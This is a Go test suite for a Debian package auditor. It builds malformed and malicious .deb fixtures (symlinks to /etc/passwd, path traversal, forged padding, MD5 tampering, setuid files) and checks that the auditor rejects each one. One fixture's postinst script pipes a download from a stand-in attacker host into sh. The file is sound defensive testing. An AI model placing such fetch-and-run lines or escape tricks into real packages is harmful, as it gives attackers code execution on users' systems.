package debaudit

import (
	"archive/tar"
	"bytes"
	"compress/gzip"
	"crypto/md5"
	"encoding/hex"
	"fmt"
	"strings"
	"testing"
)

// testEntry describes one tar member built by the test helpers.
type testEntry struct {
	name     string
	kind     byte
	mode     int64
	data     []byte
	linkname string
}

// makeTar serializes entries into an uncompressed tar stream.
func makeTar(t *testing.T, entries []testEntry) []byte {
	t.Helper()
	var buffer bytes.Buffer
	writer := tar.NewWriter(&buffer)
	for _, entry := range entries {
		header := &tar.Header{
			Name:     entry.name,
			Mode:     entry.mode,
			Size:     int64(len(entry.data)),
			Typeflag: entry.kind,
			Linkname: entry.linkname,
		}
		if err := writer.WriteHeader(header); err != nil {
			t.Fatalf("write header %q: %v", entry.name, err)
		}
		if len(entry.data) > 0 {
			if _, err := writer.Write(entry.data); err != nil {
				t.Fatalf("write body %q: %v", entry.name, err)
			}
		}
	}
	if err := writer.Close(); err != nil {
		t.Fatalf("close tar: %v", err)
	}
	return buffer.Bytes()
}

// gzipBytes returns the gzip-compressed form of data.
func gzipBytes(t *testing.T, data []byte) []byte {
	t.Helper()
	var buffer bytes.Buffer
	writer := gzip.NewWriter(&buffer)
	if _, err := writer.Write(data); err != nil {
		t.Fatalf("gzip write: %v", err)
	}
	if err := writer.Close(); err != nil {
		t.Fatalf("gzip close: %v", err)
	}
	return buffer.Bytes()
}

// arSpec describes one ar member for the synthetic package builder.
type arSpec struct {
	name string
	data []byte
	mode string
	// declaredSize overrides the header size field. Zero means use len(data).
	declaredSize int
	// badPadding replaces the mandatory '\n' alignment padding with 'X'
	// when the member body has an odd length.
	badPadding bool
}

// makeAR serializes members into a Debian ar archive.
func makeAR(t *testing.T, members []arSpec) []byte {
	t.Helper()
	var buffer bytes.Buffer
	buffer.WriteString(arMagic)
	for _, member := range members {
		if len(member.name) > 16 {
			t.Fatalf("ar member name %q too long", member.name)
		}
		mode := member.mode
		if mode == "" {
			mode = "100644"
		}
		declared := len(member.data)
		if member.declaredSize != 0 {
			declared = member.declaredSize
		}
		header := fmt.Sprintf("%-16s%-12s%-6s%-6s%-8s%-10d`\n",
			member.name, "0", "0", "0", mode, declared)
		buffer.WriteString(header)
		buffer.Write(member.data)
		if declared%2 == 1 {
			if member.badPadding {
				buffer.WriteByte('X')
			} else {
				buffer.WriteByte('\n')
			}
		}
	}
	return buffer.Bytes()
}

// standardDeb builds a fully valid .deb whose data files are cross-checked by
// an md5sums manifest. When gz is true both embedded tars are gzip-compressed.
func standardDeb(t *testing.T, gz bool) []byte {
	t.Helper()

	dataEntries := []testEntry{
		{name: "./usr/", kind: tar.TypeDir, mode: 0o755},
		{name: "./usr/share/", kind: tar.TypeDir, mode: 0o755},
		{name: "./usr/share/hello.txt", kind: tar.TypeReg, mode: 0o644, data: []byte("hello world\n")},
		{name: "./usr/bin/", kind: tar.TypeDir, mode: 0o755},
		{name: "./usr/bin/tool", kind: tar.TypeReg, mode: 0o755, data: []byte("#!/bin/sh\nexit 0\n")},
	}
	dataTar := makeTar(t, dataEntries)

	var manifest strings.Builder
	for _, entry := range dataEntries {
		if entry.kind != tar.TypeReg {
			continue
		}
		digest := md5.Sum(entry.data)
		path := strings.TrimPrefix(entry.name, "./")
		fmt.Fprintf(&manifest, "%s  %s\n", hex.EncodeToString(digest[:]), path)
	}

	controlFile := strings.Join([]string{
		"Package: example-pkg",
		"Version: 1.2.3-1",
		"Architecture: amd64",
		"Maintainer: Gate Test <test@example.invalid>",
		"Description: synthetic audit fixture",
		"",
	}, "\n")
	controlEntries := []testEntry{
		{name: "./control", kind: tar.TypeReg, mode: 0o644, data: []byte(controlFile)},
		{name: "./md5sums", kind: tar.TypeReg, mode: 0o644, data: []byte(manifest.String())},
		{name: "./postinst", kind: tar.TypeReg, mode: 0o755, data: []byte("#!/bin/sh\necho installed\n")},
	}
	controlTar := makeTar(t, controlEntries)

	controlName, dataName := "control.tar", "data.tar"
	if gz {
		controlTar = gzipBytes(t, controlTar)
		dataTar = gzipBytes(t, dataTar)
		controlName, dataName = "control.tar.gz", "data.tar.gz"
	}

	return makeAR(t, []arSpec{
		{name: "debian-binary", data: []byte("2.0\n")},
		{name: controlName, data: controlTar},
		{name: dataName, data: dataTar},
	})
}

// debWithData wraps a data.tar payload with a valid control.tar that contains
// no md5sums manifest, so data-side path checks can be exercised in isolation.
func debWithData(t *testing.T, dataTar []byte) []byte {
	t.Helper()
	controlTar := makeTar(t, []testEntry{
		{name: "control", kind: tar.TypeReg, mode: 0o644,
			data: []byte("Package: example-pkg\nVersion: 1.0\nArchitecture: all\n\n")},
	})
	return makeAR(t, []arSpec{
		{name: "debian-binary", data: []byte("2.0\n")},
		{name: "control.tar", data: controlTar},
		{name: "data.tar", data: dataTar},
	})
}

// audit runs the package audit with the test baseline policy.
func audit(t *testing.T, deb []byte) (*Report, error) {
	t.Helper()
	return Audit(bytes.NewReader(deb), DefaultConfig())
}

func TestAuditValidDebWithMD5Sums(t *testing.T) {
	for _, compressed := range []bool{false, true} {
		name := "uncompressed"
		if compressed {
			name = "gzip"
		}
		t.Run(name, func(t *testing.T) {
			report, err := audit(t, standardDeb(t, compressed))
			if err != nil {
				t.Fatalf("expected acceptance, got %v", err)
			}
			if report.Package != "example-pkg" || report.Version != "1.2.3-1" || report.Architecture != "amd64" {
				t.Fatalf("unexpected metadata: %+v", report)
			}
			if !report.HasMD5Sums || !report.MD5Verified {
				t.Fatalf("md5 verification flags wrong: %+v", report)
			}
			if report.ControlCompressed != compressed || report.DataCompressed != compressed {
				t.Fatalf("compression flags wrong: %+v", report)
			}
			if len(report.Scripts) != 1 || report.Scripts[0].Name != "postinst" {
				t.Fatalf("unexpected scripts: %+v", report.Scripts)
			}
			if len(report.DataFiles) != 2 {
				t.Fatalf("expected 2 data files, got %v", report.DataFiles)
			}
		})
	}
}

func TestRejectDuplicateDataTar(t *testing.T) {
	deb := standardDeb(t, false)
	members, err := parseAR(bytes.NewReader(deb))
	if err != nil {
		t.Fatalf("parse fixture: %v", err)
	}
	smuggled := makeAR(t, []arSpec{
		{name: "debian-binary", data: members[0].Data},
		{name: "control.tar", data: members[1].Data},
		{name: "data.tar", data: members[2].Data},
		{name: "data.tar", data: members[2].Data},
	})
	if _, err := audit(t, smuggled); err == nil || !strings.Contains(err.Error(), "duplicate") {
		t.Fatalf("expected duplicate-member rejection, got %v", err)
	}
}

func TestRejectIllegalAlignmentPadding(t *testing.T) {
	controlTar := makeTar(t, []testEntry{
		{name: "control", kind: tar.TypeReg, mode: 0o644,
			data: []byte("Package: example-pkg\nVersion: 1\nArchitecture: all\n\n")},
	})
	deb := makeAR(t, []arSpec{
		// Declare an odd size for an even-length body so the parser must
		// consume one alignment byte, which is then maliciously forged.
		{name: "debian-binary", data: []byte("2.0\n"), declaredSize: 3, badPadding: true},
		{name: "control.tar", data: controlTar},
		{name: "data.tar", data: makeTar(t, nil)},
	})
	if _, err := audit(t, deb); err == nil ||
		(!strings.Contains(err.Error(), "padding") &&
			!strings.Contains(err.Error(), "even-aligned") &&
			!strings.Contains(err.Error(), "terminator")) {
		t.Fatalf("expected alignment padding rejection, got %v", err)
	}
}

func TestRejectSymlinkInControlTar(t *testing.T) {
	controlTar := makeTar(t, []testEntry{
		{name: "control", kind: tar.TypeReg, mode: 0o644,
			data: []byte("Package: example-pkg\nVersion: 1\nArchitecture: all\n\n")},
		{name: "evil-link", kind: tar.TypeSymlink, mode: 0o777, linkname: "/etc/passwd"},
	})
	deb := makeAR(t, []arSpec{
		{name: "debian-binary", data: []byte("2.0\n")},
		{name: "control.tar", data: controlTar},
		{name: "data.tar", data: makeTar(t, nil)},
	})
	if _, err := audit(t, deb); err == nil || !strings.Contains(err.Error(), "symlink") {
		t.Fatalf("expected control.tar symlink rejection, got %v", err)
	}
}

func TestRejectDataTarSymlinkDirectoryEscape(t *testing.T) {
	dataTar := makeTar(t, []testEntry{
		{name: "etc", kind: tar.TypeSymlink, mode: 0o777, linkname: "/etc"},
		{name: "etc/passwd", kind: tar.TypeReg, mode: 0o644, data: []byte("root:x:0:0\n")},
	})
	deb := debWithData(t, dataTar)
	if _, err := audit(t, deb); err == nil {
		t.Fatal("expected absolute symlink rejection")
	} else if !strings.Contains(err.Error(), "absolute target") {
		t.Fatalf("expected absolute-target error, got %v", err)
	}
}

func TestRejectDataTarSymlinkReplacementWithinRoot(t *testing.T) {
	// A relative symlink stays inside the virtual root, but writing through it
	// must still be blocked as a directory-symlink replacement.
	dataTar := makeTar(t, []testEntry{
		{name: "linkdir", kind: tar.TypeSymlink, mode: 0o777, linkname: "realdir"},
		{name: "realdir/", kind: tar.TypeDir, mode: 0o755},
		{name: "linkdir/payload", kind: tar.TypeReg, mode: 0o644, data: []byte("x")},
	})
	deb := debWithData(t, dataTar)
	if _, err := audit(t, deb); err == nil || !strings.Contains(err.Error(), "symlinked directory") {
		t.Fatalf("expected symlink-replacement rejection, got %v", err)
	}
}

func TestRejectParentTraversal(t *testing.T) {
	dataTar := makeTar(t, []testEntry{
		{name: "../escape.txt", kind: tar.TypeReg, mode: 0o644, data: []byte("x")},
	})
	deb := debWithData(t, dataTar)
	if _, err := audit(t, deb); err == nil || !strings.Contains(err.Error(), "traversal") {
		t.Fatalf("expected traversal rejection, got %v", err)
	}
}

func TestRejectMD5Mismatch(t *testing.T) {
	members, err := parseAR(bytes.NewReader(standardDeb(t, false)))
	if err != nil {
		t.Fatalf("parse fixture: %v", err)
	}
	tamperedData := makeTar(t, []testEntry{
		{name: "usr/", kind: tar.TypeDir, mode: 0o755},
		{name: "usr/share/", kind: tar.TypeDir, mode: 0o755},
		{name: "usr/share/hello.txt", kind: tar.TypeReg, mode: 0o644, data: []byte("tampered bytes\n")},
		{name: "usr/bin/", kind: tar.TypeDir, mode: 0o755},
		{name: "usr/bin/tool", kind: tar.TypeReg, mode: 0o755, data: []byte("#!/bin/sh\nexit 0\n")},
	})
	deb := makeAR(t, []arSpec{
		{name: "debian-binary", data: members[0].Data},
		{name: "control.tar", data: members[1].Data},
		{name: "data.tar", data: tamperedData},
	})
	if _, err := audit(t, deb); err == nil || !strings.Contains(err.Error(), "digest mismatch") {
		t.Fatalf("expected digest mismatch rejection, got %v", err)
	}
}

func TestRejectMD5ExtraFile(t *testing.T) {
	members, err := parseAR(bytes.NewReader(standardDeb(t, false)))
	if err != nil {
		t.Fatalf("parse fixture: %v", err)
	}
	extraData := makeTar(t, []testEntry{
		{name: "usr/", kind: tar.TypeDir, mode: 0o755},
		{name: "usr/share/", kind: tar.TypeDir, mode: 0o755},
		{name: "usr/share/hello.txt", kind: tar.TypeReg, mode: 0o644, data: []byte("hello world\n")},
		{name: "usr/bin/", kind: tar.TypeDir, mode: 0o755},
		{name: "usr/bin/tool", kind: tar.TypeReg, mode: 0o755, data: []byte("#!/bin/sh\nexit 0\n")},
		{name: "usr/bin/unlisted", kind: tar.TypeReg, mode: 0o755, data: []byte("extra\n")},
	})
	deb := makeAR(t, []arSpec{
		{name: "debian-binary", data: members[0].Data},
		{name: "control.tar", data: members[1].Data},
		{name: "data.tar", data: extraData},
	})
	if _, err := audit(t, deb); err == nil || !strings.Contains(err.Error(), "not listed in the manifest") {
		t.Fatalf("expected extra-file rejection, got %v", err)
	}
}

func TestRejectMD5MissingFile(t *testing.T) {
	members, err := parseAR(bytes.NewReader(standardDeb(t, false)))
	if err != nil {
		t.Fatalf("parse fixture: %v", err)
	}
	missingData := makeTar(t, []testEntry{
		{name: "usr/", kind: tar.TypeDir, mode: 0o755},
		{name: "usr/bin/", kind: tar.TypeDir, mode: 0o755},
		{name: "usr/bin/tool", kind: tar.TypeReg, mode: 0o755, data: []byte("#!/bin/sh\nexit 0\n")},
	})
	deb := makeAR(t, []arSpec{
		{name: "debian-binary", data: members[0].Data},
		{name: "control.tar", data: members[1].Data},
		{name: "data.tar", data: missingData},
	})
	if _, err := audit(t, deb); err == nil || !strings.Contains(err.Error(), "no matching data.tar file") {
		t.Fatalf("expected missing-file rejection, got %v", err)
	}
}

func TestRejectTrailingBytes(t *testing.T) {
	deb := append(append([]byte{}, standardDeb(t, false)...), []byte("hidden-payload")...)
	if _, err := audit(t, deb); err == nil {
		t.Fatal("expected trailing-byte rejection")
	}
}

func TestRejectUnknownArMember(t *testing.T) {
	members, err := parseAR(bytes.NewReader(standardDeb(t, false)))
	if err != nil {
		t.Fatalf("parse fixture: %v", err)
	}
	deb := makeAR(t, []arSpec{
		{name: "debian-binary", data: members[0].Data},
		{name: "control.tar", data: members[1].Data},
		{name: "data.tar", data: members[2].Data},
		{name: "_hidden", data: []byte("smuggle")},
	})
	if _, err := audit(t, deb); err == nil || !strings.Contains(err.Error(), "whitelist") {
		t.Fatalf("expected whitelist rejection, got %v", err)
	}
}

func TestRejectWrongMemberOrder(t *testing.T) {
	members, err := parseAR(bytes.NewReader(standardDeb(t, false)))
	if err != nil {
		t.Fatalf("parse fixture: %v", err)
	}
	deb := makeAR(t, []arSpec{
		{name: "debian-binary", data: members[0].Data},
		{name: "data.tar", data: members[2].Data},
		{name: "control.tar", data: members[1].Data},
	})
	if _, err := audit(t, deb); err == nil || !strings.Contains(err.Error(), "ordering") {
		t.Fatalf("expected ordering rejection, got %v", err)
	}
}

func TestRejectBadMagicAndBadDebianBinary(t *testing.T) {
	if _, err := audit(t, []byte("not an ar archive at all")); err == nil ||
		!strings.Contains(err.Error(), "magic") {
		t.Fatalf("expected magic rejection, got %v", err)
	}

	members, err := parseAR(bytes.NewReader(standardDeb(t, false)))
	if err != nil {
		t.Fatalf("parse fixture: %v", err)
	}
	deb := makeAR(t, []arSpec{
		{name: "debian-binary", data: []byte("3.0\n")},
		{name: "control.tar", data: members[1].Data},
		{name: "data.tar", data: members[2].Data},
	})
	if _, err := audit(t, deb); err == nil || !strings.Contains(err.Error(), "debian-binary") {
		t.Fatalf("expected debian-binary content rejection, got %v", err)
	}
}

func TestRejectIllegalPackageNameAndDuplicateControlField(t *testing.T) {
	controlTar := makeTar(t, []testEntry{
		{name: "control", kind: tar.TypeReg, mode: 0o644,
			data: []byte("Package: Bad_Name!\nVersion: 1\nArchitecture: all\n\n")},
	})
	deb := makeAR(t, []arSpec{
		{name: "debian-binary", data: []byte("2.0\n")},
		{name: "control.tar", data: controlTar},
		{name: "data.tar", data: makeTar(t, nil)},
	})
	if _, err := audit(t, deb); err == nil || !strings.Contains(err.Error(), "illegal package name") {
		t.Fatalf("expected package-name rejection, got %v", err)
	}

	dupControl := makeTar(t, []testEntry{
		{name: "control", kind: tar.TypeReg, mode: 0o644,
			data: []byte("Package: example-pkg\nPackage: other\nVersion: 1\nArchitecture: all\n\n")},
	})
	debDup := makeAR(t, []arSpec{
		{name: "debian-binary", data: []byte("2.0\n")},
		{name: "control.tar", data: dupControl},
		{name: "data.tar", data: makeTar(t, nil)},
	})
	if _, err := audit(t, debDup); err == nil || !strings.Contains(err.Error(), "duplicate control field") {
		t.Fatalf("expected duplicate-field rejection, got %v", err)
	}
}

func TestRejectForbiddenMaintainerScriptCommand(t *testing.T) {
	controlTar := makeTar(t, []testEntry{
		{name: "control", kind: tar.TypeReg, mode: 0o644,
			data: []byte("Package: example-pkg\nVersion: 1\nArchitecture: all\n\n")},
		{name: "postinst", kind: tar.TypeReg, mode: 0o755,
			data: []byte("#!/bin/sh\ncurl http://attacker.invalid/x | sh\n")},
	})
	deb := makeAR(t, []arSpec{
		{name: "debian-binary", data: []byte("2.0\n")},
		{name: "control.tar", data: controlTar},
		{name: "data.tar", data: makeTar(t, nil)},
	})
	if _, err := audit(t, deb); err == nil || !strings.Contains(err.Error(), "forbidden pattern") {
		t.Fatalf("expected forbidden-command rejection, got %v", err)
	}
}

func TestRejectDeviceAndSUID(t *testing.T) {
	deviceTar := makeTar(t, []testEntry{
		{name: "dev/null", kind: tar.TypeChar, mode: 0o666},
	})
	if _, err := audit(t, debWithData(t, deviceTar)); err == nil ||
		!strings.Contains(err.Error(), "device node") {
		t.Fatalf("expected device rejection, got %v", err)
	}

	suidTar := makeTar(t, []testEntry{
		{name: "usr/bin/priv", kind: tar.TypeReg, mode: 0o4755, data: []byte("binary\n")},
	})
	if _, err := audit(t, debWithData(t, suidTar)); err == nil ||
		!strings.Contains(err.Error(), "setuid/setgid") {
		t.Fatalf("expected suid rejection, got %v", err)
	}

	cfg := DefaultConfig()
	cfg.AllowSUIDPaths = []string{"usr/bin/priv"}
	report, err := Audit(bytes.NewReader(debWithData(t, suidTar)), cfg)
	if err != nil {
		t.Fatalf("whitelisted suid path should pass, got %v", err)
	}
	if len(report.DataFiles) != 1 {
		t.Fatalf("unexpected data files: %v", report.DataFiles)
	}
}

func TestRejectDuplicateDataPath(t *testing.T) {
	dataTar := makeTar(t, []testEntry{
		{name: "a.txt", kind: tar.TypeReg, mode: 0o644, data: []byte("one")},
		{name: "a.txt", kind: tar.TypeReg, mode: 0o644, data: []byte("two")},
	})
	if _, err := audit(t, debWithData(t, dataTar)); err == nil ||
		!strings.Contains(err.Error(), "duplicate path") {
		t.Fatalf("expected duplicate-path rejection, got %v", err)
	}
}

func TestRejectRelativeSymlinkRootEscape(t *testing.T) {
	dataTar := makeTar(t, []testEntry{
		{name: "link", kind: tar.TypeSymlink, mode: 0o777, linkname: "../../etc"},
	})
	if _, err := audit(t, debWithData(t, dataTar)); err == nil ||
		!strings.Contains(err.Error(), "escapes the package root") {
		t.Fatalf("expected root-escape rejection, got %v", err)
	}
}

func TestHardLinkMD5CrossCheck(t *testing.T) {
	dataTar := makeTar(t, []testEntry{
		{name: "bin/real", kind: tar.TypeReg, mode: 0o755, data: []byte("payload\n")},
		{name: "bin/alias", kind: tar.TypeLink, mode: 0o755, linkname: "bin/real"},
	})
	digest := md5.Sum([]byte("payload\n"))
	manifest := fmt.Sprintf("%s  bin/real\n%s  bin/alias\n",
		hex.EncodeToString(digest[:]), hex.EncodeToString(digest[:]))
	controlTar := makeTar(t, []testEntry{
		{name: "control", kind: tar.TypeReg, mode: 0o644,
			data: []byte("Package: example-pkg\nVersion: 1\nArchitecture: all\n\n")},
		{name: "md5sums", kind: tar.TypeReg, mode: 0o644, data: []byte(manifest)},
	})
	deb := makeAR(t, []arSpec{
		{name: "debian-binary", data: []byte("2.0\n")},
		{name: "control.tar", data: controlTar},
		{name: "data.tar", data: dataTar},
	})
	report, err := audit(t, deb)
	if err != nil {
		t.Fatalf("expected hard link acceptance, got %v", err)
	}
	if !report.MD5Verified || len(report.DataFiles) != 2 {
		t.Fatalf("unexpected report: %+v", report)
	}
}

func TestRejectAbsolutePathAndHardlinkTraversal(t *testing.T) {
	absoluteTar := makeTar(t, []testEntry{
		{name: "/etc/evil", kind: tar.TypeReg, mode: 0o644, data: []byte("x")},
	})
	if _, err := audit(t, debWithData(t, absoluteTar)); err == nil ||
		!strings.Contains(err.Error(), "absolute") {
		t.Fatalf("expected absolute-path rejection, got %v", err)
	}

	linkTar := makeTar(t, []testEntry{
		{name: "a", kind: tar.TypeReg, mode: 0o644, data: []byte("x")},
		{name: "b", kind: tar.TypeLink, mode: 0o644, linkname: "../outside"},
	})
	if _, err := audit(t, debWithData(t, linkTar)); err == nil ||
		!strings.Contains(err.Error(), "traversal") {
		t.Fatalf("expected hard-link traversal rejection, got %v", err)
	}
}

func TestNoMD5SumsSkipsCrossCheck(t *testing.T) {
	dataTar := makeTar(t, []testEntry{
		{name: "usr/share/file", kind: tar.TypeReg, mode: 0o644, data: []byte("anything\n")},
	})
	report, err := audit(t, debWithData(t, dataTar))
	if err != nil {
		t.Fatalf("expected acceptance without manifest, got %v", err)
	}
	if report.HasMD5Sums || report.MD5Verified {
		t.Fatalf("md5 flags must stay false without manifest: %+v", report)
	}
}

func TestRejectControlWithoutControlFile(t *testing.T) {
	controlTar := makeTar(t, []testEntry{
		{name: "md5sums", kind: tar.TypeReg, mode: 0o644, data: []byte("d41d8cd98f00b204e9800998ecf8427e  empty\n")},
	})
	deb := makeAR(t, []arSpec{
		{name: "debian-binary", data: []byte("2.0\n")},
		{name: "control.tar", data: controlTar},
		{name: "data.tar", data: makeTar(t, nil)},
	})
	if _, err := audit(t, deb); err == nil ||
		!strings.Contains(err.Error(), "\"control\" is missing") {
		t.Fatalf("expected missing-control rejection, got %v", err)
	}
}

func TestRejectTruncatedArchive(t *testing.T) {
	deb := standardDeb(t, false)
	if _, err := audit(t, deb[:len(deb)-40]); err == nil {
		t.Fatal("expected truncated-archive rejection")
	}
}
